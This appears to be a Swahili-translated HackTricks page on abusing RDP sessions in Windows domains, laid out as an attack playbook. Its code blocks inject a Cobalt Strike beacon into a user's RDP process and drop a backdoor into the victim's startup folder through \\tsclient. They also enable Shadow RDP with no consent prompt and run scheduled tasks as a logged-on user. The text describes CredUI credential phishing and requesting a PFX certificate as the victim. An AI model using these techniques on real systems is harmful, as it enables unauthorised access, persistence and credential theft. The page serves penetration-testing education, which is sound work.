# <span class="translation-source-anchor" id="rdp-sessions-abuse"></span>Matumizi Mabaya ya Vipindi vya RDP

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="rdp-process-injection"></span>Uingizaji wa Mchakato kupitia RDP

Ikiwa **kikundi cha nje** kina **ufikiaji wa RDP** kwa **kompyuta** katika kikoa cha sasa, mshambulizi anayekiathiri kompyuta hiyo anaweza kusubiri mwanachama wa kikundi aunganishe.

Mtumiaji anapounganisha kupitia RDP, **mshambulizi anaweza kuhamia kwenye kipindi cha mtumiaji huyo** na kutumia vibaya ruhusa za mtumiaji huyo katika kikoa cha nje.

```bash
# Supposing the group "External Users" has RDP access in the current domain
## Find which computers they can access
## The easiest way would be with bloodhound, but you could also run:
Get-DomainGPOUserLocalGroupMapping -Identity "External Users" -LocalGroup "Remote Desktop Users" | select -expand ComputerName
#or
Find-DomainLocalGroupMember -GroupName "Remote Desktop Users" | select -expand ComputerName

# Then, compromise the listed machines, and wait til someone from the external domain logs in:
net logons
Logged on users at \\localhost:
EXT\super.admin

# With cobalt strike you could just inject a beacon inside of the RDP process
beacon> ps
 PID   PPID  Name                         Arch  Session     User
 ---   ----  ----                         ----  -------     -----
 ...
 4960  1012  rdpclip.exe                  x64   3           EXT\super.admin

beacon> inject 4960 x64 tcp-local
## From that beacon you can just run powerview modules interacting with the external domain as that user
```

Angalia **njia nyingine za kuiba vipindi kwa kutumia zana nyingine** [**kwenye ukurasa huu.**](../../network-services-pentesting/pentesting-rdp.md#session-stealing)

## <span class="translation-source-anchor" id="cross-session-authentication-relay"></span>Uelekezaji Upya wa Uthibitishaji Kati ya Vipindi

**Kipindi cha dashibodi au RDP kilicho hai** cha mtumiaji mwingine wa kikoa pia kinaweza kuwa kidokezo unapokuwa na ganda lenye mapendeleo ya chini kwenye seva pangishi hiyo hiyo. Uamilishaji wa DCOM kati ya vipindi unaweza kusababisha seva ya COM inayofaa katika kipindi hicho shirikishi kuthibitisha utambulisho wake, na zana kama RemotePotato0 au KrbRelay zinaweza kunasa au kuelekeza upya uthibitishaji huo. Si lazima mtumiaji aliyeingia awe msimamizi wa kikoa: haki finyu ya saraka, kama ruhusa ya kusoma nenosiri linalodhibitiwa la gMSA, inaweza kutosha kwa hatua nyingine ya kuhamia.<sup>[[6]](#references)[[7]](#references)[[9]](#references)</sup>

Anza kwa kutumia kitambulisho cha kipindi na utambulisho kutoka `query user`, `qwinsta`, au orodha iliyopo ya vipindi ya winPEAS. Zichukulie kama **vigezo vinavyowezekana**, si uthibitisho wa njia ya kuelekeza upya. Darasa la COM, viwango vyake vya uigaji na uthibitishaji, ufikikaji wa kipindi, uelekezaji wa ngome/OXID, ulinzi wa itifaki lengwa, na haki halisi za mtumiaji aliyeingia vyote ni muhimu. KrbRelay inaandika mifano ya LDAP, HTTP, SMB, na NTLM ya kati ya vipindi, lakini njia hizi hutegemea toleo na usanidi. Ufungamanisho wa chaneli ya LDAP ni kizuizi kingine cha kuelekeza upya kilicho upande wa lengo. Hasa, mradi wa RemotePotato0 unabainisha kuwa hali yake ya awali ya unyonyaji wa RPC-kuelekea-LDAP ilirekebishwa mwaka wa 2022; usihitimishe kuwa uelekezaji upya wa LDAP umefaulu kwa kutegemea tu kipindi kinachoonekana.<sup>[[6]](#references)[[7]](#references)[[8]](#references)[[10]](#references)</sup>

## RDPInception

Mtumiaji akiingia kupitia **RDP kwenye mashine** ambako **mshambulizi** **anamngoja** , mshambulizi ataweza **kuingiza beacon katika kipindi cha RDP cha mtumiaji** na ikiwa **mwathiriwa aliunganisha hifadhi yake** wakati wa kuingia kupitia RDP, **mshambulizi anaweza kuifikia**.

Katika hali hii unaweza tu **kuathiri** **kompyuta ya awali** ya **mwathiriwa** kwa kuandika **mlango wa nyuma** katika **folda ya kuanzisha**.

```bash
# Wait til someone logs in:
net logons
Logged on users at \\localhost:
EXT\super.admin

# With cobalt strike you could just inject a beacon inside of the RDP process
beacon> ps
 PID   PPID  Name                         Arch  Session     User
 ---   ----  ----                         ----  -------     -----
 ...
 4960  1012  rdpclip.exe                  x64   3           EXT\super.admin

beacon> inject 4960 x64 tcp-local

# There's a UNC path called tsclient which has a mount point for every drive that is being shared over RDP.
## \\tsclient\c is the C: drive on the origin machine of the RDP session
beacon> ls \\tsclient\c

 Size     Type    Last Modified         Name
 ----     ----    -------------         ----
          dir     02/10/2021 04:11:30   $Recycle.Bin
          dir     02/10/2021 03:23:44   Boot
          dir     02/20/2021 10:15:23   Config.Msi
          dir     10/18/2016 01:59:39   Documents and Settings
          [...]

# Upload backdoor to startup folder
beacon> cd \\tsclient\c\Users\<username>\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup
beacon> upload C:\Payloads\pivot.exe
```

## <span class="translation-source-anchor" id="shadow-rdp"></span>RDP ya Kivuli

Ikiwa wewe ni **msimamizi wa ndani** kwenye seva pangishi ambako mwathiriwa tayari ana **kipindi cha RDP kilicho hai**, unaweza **kutazama/kudhibiti eneo-kazi hilo bila kuiba nenosiri au kutupa kumbukumbu ya LSASS**.<sup>[[1]](#references)</sup>

Hili hutegemea sera ya **kudhibiti kwa kivuli Huduma za Eneo-kazi la Mbali** iliyohifadhiwa katika:<sup>[[2]](#references)</sup><sup>[[3]](#references)</sup>

```text
HKLM\Software\Policies\Microsoft\Windows NT\Terminal Services\Shadow
```

Thamani zinazovutia:

- `0`: Disabled
- `1`: `EnableInputNotify` (udhibiti, idhini ya mtumiaji inahitajika)
- `2`: `EnableInputNoNotify` (udhibiti, **hakuna idhini ya mtumiaji**)
- `3`: `EnableNoInputNotify` (kutazama pekee, idhini ya mtumiaji inahitajika)
- `4`: `EnableNoInputNoNotify` (kutazama pekee, **hakuna idhini ya mtumiaji**)

```cmd
:: Check the policy
reg query "HKLM\SOFTWARE\Policies\Microsoft\Windows NT\Terminal Services" /v Shadow

:: Enable interaction without consent
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows NT\Terminal Services" /v Shadow /t REG_DWORD /d 2 /f

:: Enumerate sessions and shadow the target one
quser /server:<HOST>
mstsc /v:<HOST> /shadow:<SESSION_ID> /control /noconsentprompt /prompt
```

Hili ni muhimu hasa pale mtumiaji mwenye haki za juu aliyeunganisha kupitia RDP anapoacha eneo-kazi ambalo halijafungwa, kipindi cha KeePass, dashibodi ya MMC, kipindi cha kivinjari au ganda la msimamizi vikiwa wazi.

## <span class="translation-source-anchor" id="scheduled-tasks-as-logged-on-user"></span>Majukumu Yaliyopangwa Kama Mtumiaji Aliyeingia

Ikiwa wewe ni **msimamizi wa ndani** na mtumiaji lengwa **ameingia kwa sasa**, Kipanga Ratiba ya Kazi kinaweza kuanzisha msimbo **kama mtumiaji huyo bila nenosiri lake**.<sup>[[1]](#references)</sup><sup>[[4]](#references)</sup>

Hii hugeuza kipindi cha sasa cha mtumiaji cha kuingia kuwa njia ya kutekeleza msimbo:

```cmd
schtasks /create /S <HOST> /RU "<DOMAIN\\user>" /SC ONCE /ST 00:00 /TN "Updater" /TR "cmd.exe /c whoami > C:\\Windows\\Temp\\whoami.txt"
schtasks /run /S <HOST> /TN "Updater"
```

Notes:

- Ikiwa mtumiaji **hajaingia**, kwa kawaida Windows huhitaji nenosiri ili kuunda kazi itakayoendeshwa kama mtumiaji huyo.
- Ikiwa mtumiaji **ameingia**, kazi inaweza kutumia tena muktadha uliopo wa kuingia.
- Hii ni njia ya vitendo ya kutekeleza vitendo vya GUI au kuzindua programu katika kipindi cha mwathiriwa bila kugusa LSASS.

## <span class="translation-source-anchor" id="credui-prompt-abuse-from-the-victim-session"></span>Matumizi Mabaya ya Kidokezo cha CredUI Kutoka Katika Kipindi cha Mwathiriwa

Ukishaweza kutekeleza msimbo **ndani ya eneo-kazi wasilianifu la mwathiriwa** (kwa mfano kupitia **Shadow RDP** au **kazi iliyopangwa inayoendeshwa kama mtumiaji huyo**), unaweza kuonyesha **kidokezo halisi cha Windows cha kuingiza kitambulisho** kwa kutumia API za CredUI na kuvuna vitambulisho vilivyoingizwa na mwathiriwa.<sup>[[1]](#references)</sup>

API husika:

- `CredUIPromptForWindowsCredentials`
- `CredUnPackAuthenticationBuffer`

Mtiririko wa kawaida:

1. Zindua programu katika kipindi cha mwathiriwa.
2. Onyesha kidokezo cha uthibitishaji wa kikoa kinacholingana na utambulisho wa chapa ya kikoa cha sasa.
3. Fungua bafa ya uthibitishaji iliyorejeshwa.
4. Thibitisha vitambulisho vilivyotolewa na, kwa hiari, endelea kuonyesha kidokezo hadi vitambulisho halali viingizwe.

Hii ni muhimu kwa **hadaa kwenye kifaa** kwa sababu kidokezo huonyeshwa na API za kawaida za Windows badala ya fomu ghushi ya HTML.

## <span class="translation-source-anchor" id="requesting-a-pfx-in-the-victim-context"></span>Kuomba PFX Katika Muktadha wa Mwathiriwa

Mbinu ileile ya **kazi iliyopangwa kama mtumiaji** inaweza kutumiwa kuomba **cheti/PFX kama mwathiriwa aliyeingia**. Cheti hicho kinaweza kutumiwa baadaye kwa **uthibitishaji wa AD** kama mtumiaji huyo, hivyo kuepuka kabisa kuiba nenosiri.<sup>[[1]](#references)</sup><sup>[[5]](#references)</sup>

Mtiririko wa jumla:

1. Pata **haki za msimamizi wa ndani** kwenye kifaa ambacho mwathiriwa ameingia.
2. Tekeleza mantiki ya uandikishaji/uuzaji nje kama mwathiriwa kwa kutumia **kazi iliyopangwa**.
3. Hamisha **PFX** iliyopatikana.
4. Tumia PFX kwa uthibitishaji wa AD unaotegemea PKINIT/cheti.

Tazama kurasa za AD CS kwa matumizi mabaya yanayofuata:

{{#ref}}
ad-certificates/account-persistence.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [SensePost - Kutoka mitandao tambarare hadi vikoa vilivyofungwa kwa kutumia miundo ya upangaji wa viwango](https://sensepost.com/blog/2026/from-flat-networks-to-locked-up-domains-with-tiering-models/)
- [2] [Microsoft Learn – chaguo za kipindi kivuli cha `mstsc`](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/mstsc)
- [3] [NetExec - Ombi la PR #465 la programu-jalizi ya Shadow RDP](https://github.com/Pennyw0rth/NetExec/pull/465)
- [4] [NetExec - moduli ya schtask_as](https://github.com/Pennyw0rth/NetExec/blob/main/nxc/modules/schtask_as.py)
- [5] [NetExec - Ombi la PR #908 la PFX kupitia kazi iliyoratibiwa](https://github.com/Pennyw0rth/NetExec/pull/908)
- [6] [RemotePotato0 - uanzishaji wa DCOM kati ya vipindi na vikwazo vya sasa](https://github.com/antonioCoco/RemotePotato0)
- [7] [KrbRelay - mifano ya uelekezaji upya kati ya vipindi na mahitaji ya CLSID](https://github.com/cube0x0/KrbRelay)
- [8] [Microsoft - amri ya kuuliza kipindi](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/query-session)
- [9] [Microsoft - sifa ya ms-DS-GroupMSAMembership](https://learn.microsoft.com/en-us/windows/win32/adschema/a-msds-groupmsamembership)
- [10] [Microsoft - uunganishaji wa chaneli ya LDAP na ulinzi dhidi ya uelekezaji upya](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/ldap-channel-binding)

{{#include ../../banners/hacktricks-training.md}}
